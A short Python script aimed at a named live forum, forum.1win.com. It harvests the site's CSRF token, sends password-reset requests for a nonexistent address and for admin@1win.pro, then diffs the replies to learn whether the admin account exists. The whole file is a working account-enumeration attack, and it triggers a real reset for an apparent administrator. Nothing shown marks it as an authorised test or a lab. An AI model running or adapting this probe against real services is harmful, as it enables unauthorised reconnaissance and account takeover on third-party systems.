import sys; sys.path.insert(0, '.')
from tools.session_harvester import SessionHarvester
import os
from urllib.parse import urlparse

h = SessionHarvester('https://forum.1win.com')
h.harvest_homepage()
csrf = h.session_data.get('csrf_key', '')
reset_url = h.target + "/index.php?app=core&module=system&controller=lostpass"

def test_reset(email):
    print(f"Testing reset for: {email}")
    resp = h._curl_browser(reset_url, method='POST', data=f'email={email}&csrfKey={csrf}', extra_headers={"Content-Type": "application/x-www-form-urlencoded", "Referer": reset_url})
    body = resp["body"]
    print(f"STATUS: {resp['status']}")
    # Look for success or error indicators
    success = "sent" in body.lower() or "check your email" in body.lower()
    error = "error" in body.lower() or "wrong" in body.lower() or "match our records" in body.lower()
    print(f"SUCCESS indicators: {success}")
    print(f"ERROR indicators: {error}")
    # Print a snippet from the middle
    print(f"BODY Snippet: {body[5000:5500].replace('\\n', ' ')}")
    return body

body_invalid = test_reset("nonexistent_user_99999@yahoo.com")
print("=" * 50)
body_valid = test_reset("admin@1win.pro")

if body_invalid != body_valid:
    print("[!] RESPONSES DIFFER!")
    # Find the first index where they differ
    for i in range(min(len(body_invalid), len(body_valid))):
        if body_invalid[i] != body_valid[i]:
            print(f"Difference starts at index {i}")
            print(f"Invalid char: {body_invalid[i:i+50]}")
            print(f"Valid char: {body_valid[i:i+50]}")
            break
else:
    print("Responses are identical.")
